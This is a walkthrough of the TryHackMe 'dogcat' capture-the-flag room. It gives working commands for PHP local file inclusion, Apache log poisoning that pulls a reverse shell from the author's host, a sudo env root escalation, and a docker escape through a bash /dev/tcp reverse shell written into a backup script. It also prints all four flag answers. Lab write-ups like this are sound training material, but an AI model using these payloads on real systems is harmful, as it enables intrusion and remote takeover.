
A medium CTF challenge on TryHackMe.
Description: *I made a website where you can look at pictures of dogs and/or cats! Exploit a PHP application via LFI and break out of a docker container.*

First - nmap scan - `nmap -A -v -p- -T4 10.114.170.252`

Results:
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 24:31:19:2a:b1:97:1a:04:4e:2c:36:ac:84:0a:75:87 (RSA)
|   256 21:3d:46:18:93:aa:f9:e7:c9:b5:4c:0f:16:0b:71:e1 (ECDSA)
|_  256 c1:fb:7d:73:2b:57:4a:8b:dc:d7:6f:49:bb:3b:d0:20 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: dogcat
|_http-server-header: Apache/2.4.38 (Debian)
```

I moved to the website and it's quite simple. I could choose between seeing cat or dog picture.
After choosing one option, the browser sends `GET` request to `/?view=dog` or `?view=cat`. Also from response I knew that server is running `PHP/7.4.3`.

First I tried to exploit `/?view=` parameter for LFI, but I couldn't find working payload. So, I took a hint from THM for first flag - *There's more to _view_ than just cats and dogs...*, then I started playing with other animal names, and finally I thought maybe I will use room's name for payload? And I put `dog/cat` into parameter, and I cause an error in response:
```
<br>
        Here you go!<br />
<b>Warning</b>:  include(dog/cat.php): failed to open stream: No such file or directory in <b>/var/www/html/index.php</b> on line <b>24</b><br />
<br />
<b>Warning</b>:  include(): Failed opening 'dog/cat.php' for inclusion (include_path='.:/usr/local/lib/php') in <b>/var/www/html/index.php</b> on line <b>24</b><br />
    </div>
</body>

</html>
```

From this code snippet, I found out few things:
- The `include()` function is used. The application dynamically includes a file based on user input.
- The `.php` extension is appended automatically.
- Full server path - `/var/www/html/index.php`

After a while I found a working payload exploiting LFI: `/?view=php://filter/read=convert.base64-encode/resource=./dog/../index`
The response contained base64 encoded `index.php` file.
After decoding it, I could read everything.
```
<!DOCTYPE HTML>
<html>

<head>
    <title>dogcat</title>
    <link rel="stylesheet" type="text/css" href="/style.css">
</head>

<body>
    <h1>dogcat</h1>
    <i>a gallery of various dogs or cats</i>

    <div>
        <h2>What would you like to see?</h2>
        <a href="/?view=dog"><button id="dog">A dog</button></a> <a href="/?view=cat"><button id="cat">A cat</button></a><br>
        <?php
            function containsStr($str, $substr) {
                return strpos($str, $substr) !== false;
            }
            $ext = isset($_GET["ext"]) ? $_GET["ext"] : '.php';
            if(isset($_GET['view'])) {
                if(containsStr($_GET['view'], 'dog') || containsStr($_GET['view'], 'cat')) {
                    echo 'Here you go!';
                    include $_GET['view'] . $ext;
                } else {
                    echo 'Sorry, only dogs or cats are allowed.';
                }
            }
        ?>
    </div>
</body>

</html>
```

From `index.php` I found out that:
- `view` must contain substring `dog` or `cat`
- The included suffix is controlled by `?ext=`. By default it appends `.php`, but if I pass `&ext=` with an empty value, it appends nothing.

So, when I used `/?view=./dog/../../../../etc/passwd&ext=` payload, the response contained `/etc/passwd` file.
Next, I tried exploiting RCE via Apache log poisoning.

Step by step:
- I created `shell.php` file with pentestmonkey's php rev shell in it.
- Then I ran python3 http server.
- I poisoned the log - `curl -s -A "<?php file_put_contents('/var/www/html/shell.php',file_get_contents('http://192.168.138.2:8000/shell.php'));?>" "http://10.112.137.136/" >/dev/null`
- I triggered execution - `curl -s "http://10.112.137.136/?view=./dog/../../../../var/log/apache2/access.log&ext="`
- I started listener - `nc -lvnp 4444`
- Lastly I accessed a file, browsing to `http://10.112.137.136/shell.php`

And I got rev shell as `www-data`.
In `/var/www` I found file `flag2_QMW7JvaY2LvK.txt`. Inside I found second flag.

**What is flag 2?**
**Answer: THM{LF1_t0_RC3_aec3fb}**

In the `/var/www/html` directory I found file `flag.php` - it is a missing first flag. I could read it using `cat flag.php` or pop it up with `/?view=` parameter with `php://filter/read=convert.base64-encode/resource=./dog/../flag`. The response contained base64 encoded content of `flag.php` file.

**What is flag 1?**
**Answer: THM{Th1s_1s_N0t_4_Catdog_ab67edfa}**

I ran command based Linux enumeration, and the output of `sudo -l` was promising. I can run `/usr/bin/env` as root without password.
I checked gtfobins and I found exploit to escalate my privileges to root.
I simply ran `sudo env /bin/sh`, and I got shell as `root`.

I went to `/root` directory and there was third flag.

**What is flag 3?**
**Answer: THM{D1ff3r3nt_3nv1ronments_874112}**

So, as the room description said, I was in the docker container, and in order to grab last flag I need to escape it.
In the `/opt/backups` I found a script - `backup.sh`, which simply creating a backup file of `/root/container` directory.
So, I abused it by changing it contents to bash reverse shell:
-  `echo "#!/bin/bash" > /opt/backups/backup.sh`
- `echo "/bin/bash -c 'bash -i >& /dev/tcp/192.168.138.2/1337 0>&1'" >> /opt/backups/backup.sh`
- `./backup.sh`

I waited a little, and I got reverse shell as `root` outside the docker container.
Last flag was in the `/root` directory.

**What is flag 4?**
**Answer: THM{esc4l4tions_on_esc4l4tions_on_esc4l4tions_7a52b17dba6ebb0dc38bc1049bcba02d}**


